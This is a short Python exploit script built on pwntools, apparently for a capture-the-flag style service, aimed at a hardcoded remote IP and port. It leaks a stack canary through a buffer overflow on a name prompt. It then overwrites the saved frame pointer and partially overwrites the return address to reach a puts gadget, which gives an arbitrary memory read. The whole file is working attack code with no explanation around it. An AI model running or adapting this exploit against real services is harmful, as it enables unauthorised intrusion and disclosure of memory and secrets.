#!/usr/bin/env python3
"""Leak arbitrary memory using the remote vuln's puts(buf) primitive at 0x12a1
with a controlled rbp (saved rbp = target+0x50)."""
import sys, time
from pwn import *

context.log_level = "error"
HOST, PORT = "169.58.126.107", 5000
PUTS_SEQ = 0x12a1

def leak(target, timeout=2.5):
    io = remote(HOST, PORT, timeout=timeout)
    try:
        io.recvuntil(b"Enter your name: ", timeout=timeout)
        io.send(b"A"*72 + b"\x41")
        io.recvuntil(b"Hello, ", timeout=timeout)
        d = io.recvline(timeout=timeout)
        if len(d) < 86:
            io.close(); return None
        canary = b"\x00" + d[73:80]
        io.recvuntil(b"Leave a message for the vault keeper: ", timeout=timeout)
        io.send(b"B"*72 + canary + p64(target + 0x50) + p16(PUTS_SEQ))
        out = io.recvrepeat(1.0)
    except Exception:
        out = b""
    finally:
        io.close()
    marker = b"Message received.\n"
    if marker in out:
        rest = out.split(marker, 1)[1]
        return rest
    return out

if __name__ == "__main__":
    for a in sys.argv[1:]:
        t = int(a, 16)
        r = leak(t)
        print(f"TARGET {t:#x} -> {r!r}")
